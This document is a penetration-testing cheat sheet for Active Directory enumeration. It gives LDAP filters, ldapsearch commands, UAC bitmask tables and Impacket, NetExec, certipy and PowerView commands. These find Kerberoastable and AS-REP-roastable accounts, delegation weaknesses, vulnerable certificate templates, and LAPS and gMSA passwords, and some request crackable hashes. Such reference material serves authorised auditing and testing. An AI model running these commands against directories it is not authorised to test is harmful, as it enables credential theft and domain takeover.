# AD LDAP Search Queries

Raw `ldapsearch` filters, attribute queries, UAC bitmasks, and tool-specific syntax for Active Directory enumeration.

## 1. LDAP Basics & Syntax

```text
(attribute=value)           # Exact match
(attribute=*)               # Attribute exists (present)
(!(attribute=*))            # Attribute does NOT exist
(attribute=*partial*)       # Substring / wildcard match
(&(filter1)(filter2))       # AND
(|(filter1)(filter2))       # OR
(!(filter))                 # NOT
```

### Search Scopes & Base DNs

| Scope | `ldapsearch` flag | Meaning |
|---|---|---|
| `base` | `-s base` | Only the base DN object |
| `one` | `-s one` | One level below base DN |
| `sub` | `-s sub` | Entire subtree (default) |

```text
DC=<DOMAIN>,DC=<TLD>                                                   # Domain root
CN=Users,DC=<DOMAIN>,DC=<TLD>                                          # Default users container
CN=Computers,DC=<DOMAIN>,DC=<TLD>                                      # Default computers container
OU=<OU_NAME>,DC=<DOMAIN>,DC=<TLD>                                      # Custom OU
CN=Configuration,DC=<DOMAIN>,DC=<TLD>                                  # Configuration partition
CN=Schema,CN=Configuration,DC=<DOMAIN>,DC=<TLD>                        # Schema partition
CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<TLD> # ADCS objects
```

### Base Command & Authentication Modes

```bash
# Simple bind (cleartext; use ldaps://<DC_IP>:636 when available)
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' -s sub '(filter)' attr1 attr2

# SASL / GSSAPI (Kerberos TGT)
export KRB5CCNAME=<CCACHE_FILE>
ldapsearch -H ldap://<DC_IP> -Y GSSAPI -b 'DC=<DOMAIN>,DC=<TLD>' '(filter)'

# Null / anonymous bind
ldapsearch -H ldap://<DC_IP> -x -b 'DC=<DOMAIN>,DC=<TLD>' '(filter)'
```

---

## 2. User Enumeration

```bash
# All users
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(objectClass=user)' \
  sAMAccountName displayName mail description userAccountControl memberOf pwdLastSet lastLogon

# All attributes for a specific user
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(sAMAccountName=<TARGET_USER>)'
```

```text
# Enabled users only (exclude ACCOUNTDISABLE 0x2)
(&(objectClass=user)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))

# Users with description set (often contains passwords)
(&(objectClass=user)(description=*))

# Password never expires (0x10000) / Password not required (0x20) / Locked out (0x10)
(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=65536))
(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=32))
(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=16))

# Stale / dormant users (lastLogonTimestamp <= FILETIME)
(&(objectClass=user)(lastLogonTimestamp<=<FILETIME_90_DAYS_AGO>))

# Find by username, email, or displayName
(&(objectClass=user)(sAMAccountName=<TARGET_USER>))
(&(objectClass=user)(mail=<TARGET_USER>@<DOMAIN>))
(&(objectClass=user)(displayName=*<NAME>*))

# Recursive group membership (LDAP_MATCHING_RULE_IN_CHAIN)
(&(objectClass=user)(memberOf:1.2.840.113556.1.4.1941:=CN=Domain Admins,CN=Users,DC=<DOMAIN>,DC=<TLD>))

# Users with SID History / AdminCount=1 / NOT_DELEGATED (0x100000)
(&(objectClass=user)(sIDHistory=*))
(&(objectClass=user)(adminCount=1))
(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=1048576))
```

---

## 3. Computer & Group Enumeration

```bash
# All computers
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(objectClass=computer)' \
  sAMAccountName dNSHostName operatingSystem operatingSystemVersion lastLogon

# Domain Controllers (primaryGroupID=516 or UAC 0x2000) & RODCs (primaryGroupID=521)
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(&(objectClass=computer)(primaryGroupID=516))' dNSHostName operatingSystem

# Computers by OS
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(&(objectClass=computer)(operatingSystem=*Server*))' dNSHostName operatingSystem

# All groups
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(objectClass=group)' sAMAccountName description member

# Groups a user belongs to (recursive)
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(member:1.2.840.113556.1.4.1941:=CN=<TARGET_USER>,CN=Users,DC=<DOMAIN>,DC=<TLD>)' sAMAccountName
```

---

## 4. Domain, Forest, Policy & Trusts

```bash
# Domain info, functional level, and MachineAccountQuota
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' -s base '(objectClass=*)' \
  defaultNamingContext dnsRoot name objectSid ms-DS-MachineAccountQuota msDS-Behavior-Version \
  lockoutThreshold maxPwdAge minPwdAge minPwdLength pwdHistoryLength

# Forest partitions
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Partitions,CN=Configuration,DC=<DOMAIN>,DC=<TLD>' '(objectClass=crossRef)' \
  nCName dnsRoot netBIOSName

# Fine-Grained Password Policies (PSOs)
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Password Settings Container,CN=System,DC=<DOMAIN>,DC=<TLD>' \
  '(objectClass=msDS-PasswordSettings)' \
  name msDS-MinimumPasswordLength msDS-LockoutThreshold msDS-PSOAppliesTo

# Domain trusts (check trustAttributes for 0x4 = SID filtering)
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=System,DC=<DOMAIN>,DC=<TLD>' '(objectClass=trustedDomain)' \
  name trustDirection trustType trustAttributes flatName
```

---

## 5. Kerberos, Delegation, ADCS, LAPS, gMSA & GPOs

```bash
# Kerberoastable accounts (SPN set, not krbtgt, enabled)
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(&(objectClass=user)(servicePrincipalName=*)(!(sAMAccountName=krbtgt))(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' \
  sAMAccountName servicePrincipalName memberOf pwdLastSet

# AS-REP Roastable accounts (DONT_REQUIRE_PREAUTH 0x400000)
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' \
  sAMAccountName userAccountControl

# Unconstrained Delegation (0x80000), excluding DCs
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(&(userAccountControl:1.2.840.113556.1.4.803:=524288)(!(primaryGroupID=516))(!(primaryGroupID=521)))' \
  sAMAccountName dNSHostName

# Constrained Delegation & RBCD
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(msDS-AllowedToDelegateTo=*)' sAMAccountName msDS-AllowedToDelegateTo userAccountControl
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)' sAMAccountName msDS-AllowedToActOnBehalfOfOtherIdentity

# ADCS Certificate Templates & Enrollment Services (CAs)
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<TLD>' \
  '(objectClass=pKICertificateTemplate)' name msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag pKIExtendedKeyUsage
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<TLD>' \
  '(objectClass=pKIEnrollmentService)' name dNSHostName certificateTemplates

# LAPS v1 / v2 & gMSA
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(&(objectClass=computer)(ms-Mcs-AdmPwd=*))' sAMAccountName ms-Mcs-AdmPwd
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(&(objectClass=computer)(msLAPS-Password=*))' sAMAccountName msLAPS-Password
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(objectClass=msDS-GroupManagedServiceAccount)' sAMAccountName msDS-GroupMSAMembership

# GPOs, OUs, and AdminSDHolder
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Policies,CN=System,DC=<DOMAIN>,DC=<TLD>' '(objectClass=groupPolicyContainer)' name displayName gPCFileSysPath
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(gPLink=*)' distinguishedName gPLink gPOptions
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=AdminSDHolder,CN=System,DC=<DOMAIN>,DC=<TLD>' -s base '(objectClass=*)' nTSecurityDescriptor
```

---

## 6. UAC Bitmask & Matching Rule Reference

| Bit (Hex) | Decimal | Flag Name | Meaning |
|---|---|---|---|
| `0x2` | `2` | `ACCOUNTDISABLE` | Account disabled |
| `0x10` | `16` | `LOCKOUT` | Account locked out |
| `0x20` | `32` | `PASSWD_NOTREQD` | Password not required |
| `0x10000` | `65536` | `DONT_EXPIRE_PASSWORD` | Password never expires |
| `0x80000` | `524288` | `TRUSTED_FOR_DELEGATION` | Unconstrained delegation |
| `0x100000` | `1048576` | `NOT_DELEGATED` | Account cannot be delegated |
| `0x400000` | `4194304` | `DONT_REQUIRE_PREAUTH` | AS-REP Roastable |
| `0x1000000` | `16777216` | `TRUSTED_TO_AUTH_FOR_DELEGATION` | Protocol Transition (S4U2Self) |

| OID | Name | Usage |
|---|---|---|
| `1.2.840.113556.1.4.803` | `LDAP_MATCHING_RULE_BIT_AND` | Match if ALL specified bits are set |
| `1.2.840.113556.1.4.804` | `LDAP_MATCHING_RULE_BIT_OR` | Match if ANY specified bit is set |
| `1.2.840.113556.1.4.1941` | `LDAP_MATCHING_RULE_IN_CHAIN` | Recursive group membership traversal |

---

## 7. Tool-Specific Quick Reference

```bash
# Impacket
impacket-findDelegation '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP>
impacket-GetUserSPNs '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP> -request -outputfile <KERBEROAST_OUTPUT>
impacket-GetNPUsers '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP> -request -format hashcat -outputfile <ASREP_OUTPUT>
impacket-dacledit -action read -target '<TARGET_USER>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# NetExec (nxc)
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --users --groups --computers
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --gmsa --trusted-for-delegation --password-not-required
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M laps -M adcs -M maq -M ldap-checker

# BloodyAD
bloodyAD -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' --host <DC_IP> get object '<TARGET_USER>' --attr nTSecurityDescriptor
bloodyAD -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' --host <DC_IP> get search --filter '(LDAP_FILTER)' --attr attr1,attr2

# windapsearch / ldapdomaindump / gMSADumper / certipy
windapsearch -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --dc <DC_IP> -m privileged-users
ldapdomaindump -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' <DC_IP> -o /tmp/lddump/
gMSADumper.py -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -l <DC_IP>
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
```

```powershell
# PowerView
Get-DomainUser -SPN
Get-DomainComputer -Unconstrained
Get-DomainComputer -TrustedToAuth
Get-DomainObjectAcl -Identity '<TARGET_USER>' -ResolveGUIDs
Find-InterestingDomainAcl -ResolveGUIDs
Get-DomainGPO
Get-DomainTrust
```
